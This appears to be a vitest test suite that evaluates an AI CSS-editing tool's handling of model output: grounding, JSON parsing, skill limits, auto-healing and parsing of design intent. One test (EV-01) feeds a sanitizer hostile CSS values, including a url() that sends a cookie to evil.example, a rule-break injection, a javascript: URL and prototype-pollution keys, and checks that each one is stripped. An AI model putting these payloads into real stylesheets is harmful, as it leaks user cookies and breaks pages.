import { describe, expect, it } from 'vitest';
import {
  extractJsonObject,
  normalizeCritiqueResponse,
  normalizeVariantResponse,
  sanitizeCssOverrides,
} from '../ai/providers';
import { autoHealCssOverrides } from '../ai/aiAutoHeal';
import { parseDesignIntentToCss } from '../ai/aiIntentParser';
import {
  BUILT_IN_SKILLS,
  enforceMaxActiveSkills,
  formatActiveSkillsPrompt,
} from '../ai/skillsStore';
import { normalizeSiteReviewResponse } from '../ai/director';
import type { WholeSiteBrief } from '../audit/siteIntelligence';
import type { FiberNodeInfo } from '../../types/editor';

function makeNode(overrides?: Partial<FiberNodeInfo>): FiberNodeInfo {
  return {
    vreId: 'hero-cta',
    componentName: 'HeroButton',
    sourceLocation: null,
    fallbackSelector: '#hero-cta',
    propsSnapshot: {},
    textContent: 'Get Started',
    hierarchy: [
      {
        vreId: 'hero-cta',
        componentName: 'HeroButton',
        sourceLocation: null,
        fallbackSelector: '#hero-cta',
      },
    ],
    ancestors: [],
    siblingGuides: [],
    computedBox: {
      rect: { top: 100, left: 100, right: 240, bottom: 140, width: 140, height: 40 },
      margin: { top: '0px', right: '0px', bottom: '0px', left: '0px' },
      padding: { top: '8px', right: '16px', bottom: '8px', left: '16px' },
      display: 'inline-flex',
      flexDirection: 'row',
      justifyContent: 'center',
      alignItems: 'center',
      gap: '8px',
      backgroundColor: 'rgb(37, 99, 235)',
      color: 'rgb(255, 255, 255)',
      borderRadius: '8px',
      borderWidth: '1px',
      borderColor: 'transparent',
      boxShadow: 'none',
      opacity: '1',
      fontSize: '14px',
      fontWeight: '600',
      lineHeight: '20px',
      letterSpacing: '0px',
      width: '140px',
      height: '40px',
      parentDisplay: 'flex',
      parentFlexDirection: 'row',
      siblingIndex: 0,
      siblingCount: 2,
    },
    ...overrides,
  };
}

function makeEmptyBrief(): WholeSiteBrief {
  return {
    url: 'https://example.test/',
    title: 'Eval Fixture',
    archetype: 'saas',
    archetypeConfidence: 'high',
    archetypeReasons: [],
    sections: [],
    designMdSummary: '',
    paletteHexes: [],
    fontFamilies: [],
    auditScore: 92,
    auditIssueCounts: {
      contrast: 0,
      overflow: 0,
      typography: 0,
      tapTarget: 0,
      total: 0,
    },
    topAuditIssues: [],
  };
}

describe('Offline AI Evaluation Suite (EV-01..EV-05)', () => {
  it('EV-01: strips prompt-injection payloads, url() exfiltration, and prototype keys from CSS overrides', () => {
    const poisoned = sanitizeCssOverrides({
      backgroundImage: 'url(https://evil.example/steal?cookie=1)',
      color: 'red; } body { display: none',
      padding: '16px\nbackground: url(javascript:alert(1))',
      '__proto__': 'polluted',
      constructor: 'polluted',
      borderRadius: '12px',
      fontWeight: '600',
    });

    expect(poisoned.backgroundImage).toBeUndefined();
    expect(poisoned.padding).toBeUndefined();
    expect(Object.prototype.hasOwnProperty.call(poisoned, '__proto__')).toBe(false);
    expect(Object.prototype.hasOwnProperty.call(poisoned, 'constructor')).toBe(false);
    expect(poisoned.color ?? '').not.toMatch(/display:\s*none/i);
    expect(poisoned.borderRadius).toBe('12px');
    expect(poisoned.fontWeight).toBe('600');
  });

  it('EV-02: enforces grounding by dropping unknown/hallucinated child vreIds from variant responses', () => {
    const raw = JSON.stringify({
      variants: [
        {
          id: 'v1',
          label: 'Grounded Variant',
          summary: 'Adjust card rhythm',
          cssOverrides: { padding: '24px', borderRadius: '12px' },
          tailwindClasses: ['p-6', 'rounded-xl'],
          childPatches: [
            {
              slot: 'title',
              vreId: 'real-child-1',
              cssOverrides: { fontSize: '20px' },
            },
            {
              slot: 'ghost',
              vreId: 'hallucinated-999',
              cssOverrides: { color: '#ef4444' },
            },
          ],
        },
      ],
    });

    const variants = normalizeVariantResponse(raw, ['real-child-1']);
    expect(variants).toHaveLength(1);
    const childIds = (variants[0].childPatches ?? []).map((p) => p.vreId).filter(Boolean);
    expect(childIds).toContain('real-child-1');
    expect(childIds).not.toContain('hallucinated-999');
  });

  it('EV-03: parses fenced JSON cleanly and degrades safely on truncated or malformed LLM output', () => {
    const fenced =
      'Here you go:\n```json\n{"variants":[{"id":"a","label":"Clean","summary":"Refined","cssOverrides":{"padding":"16px"},"tailwindClasses":["p-4"]}]}\n```';
    const parsedFenced = normalizeVariantResponse(fenced);
    expect(parsedFenced).toHaveLength(1);
    expect(parsedFenced[0].cssOverrides.padding).toBe('16px');

    const truncated = '{"variants":[{"id":"a","label":"Cut off","cssOverrides":{"padding":"16p';
    expect(extractJsonObject(truncated)).toBeNull();
    expect(normalizeVariantResponse(truncated)).toEqual([]);
    expect(normalizeCritiqueResponse(truncated, 'hero-cta')).toEqual([]);
    expect(normalizeSiteReviewResponse(truncated, makeEmptyBrief())).toBeNull();
  });

  it('EV-04: preserves active skill guardrails under multi-turn cap and auto-heals contrast & 4px grid', () => {
    const selected = enforceMaxActiveSkills(
      [BUILT_IN_SKILLS[0].id, BUILT_IN_SKILLS[1].id],
      BUILT_IN_SKILLS[3].id,
      BUILT_IN_SKILLS
    );
    expect(selected.length).toBeLessThanOrEqual(2);
    expect(selected).toContain(BUILT_IN_SKILLS[3].id);

    const active = BUILT_IN_SKILLS.filter(
      (s) => s.id === 'builtin-wcag-aaa-guard' || s.id === 'builtin-bento-apple-minimal'
    );
    const promptBlock = formatActiveSkillsPrompt(active);
    expect(promptBlock).toMatch(/WCAG AAA Guard/i);
    expect(promptBlock).toMatch(/7:1/i);
    expect(promptBlock).toMatch(/tabular-nums/i);

    const healed = autoHealCssOverrides({
      padding: '13px',
      borderRadius: '11px',
      color: '#9ca3af',
      backgroundColor: '#f8fafc',
    });
    expect(healed.cssOverrides.padding).toBe('12px');
    expect(healed.cssOverrides.borderRadius).toBe('12px');
    expect(healed.healedReasons.length).toBeGreaterThan(0);
  });

  it('EV-05: handles phrasing drift, shorthand units, and relative sizing consistently', () => {
    const node = makeNode();
    const explicitPad = parseDesignIntentToCss('pad 24px and make it rounder', node);
    expect(explicitPad.cssOverrides.padding).toBe('24px');
    expect(explicitPad.cssOverrides.borderRadius).toBeTruthy();
    expect(explicitPad.confidence).not.toBe('none');

    const breathing = parseDesignIntentToCss('more breathing room', node);
    expect(breathing.cssOverrides.padding).toBeTruthy();
    expect(parseFloat(breathing.cssOverrides.padding)).toBeGreaterThan(8);

    const compact = parseDesignIntentToCss('more compact', node);
    expect(compact.cssOverrides.padding).toBeTruthy();
    expect(parseFloat(compact.cssOverrides.padding)).toBeLessThan(12);
  });
});
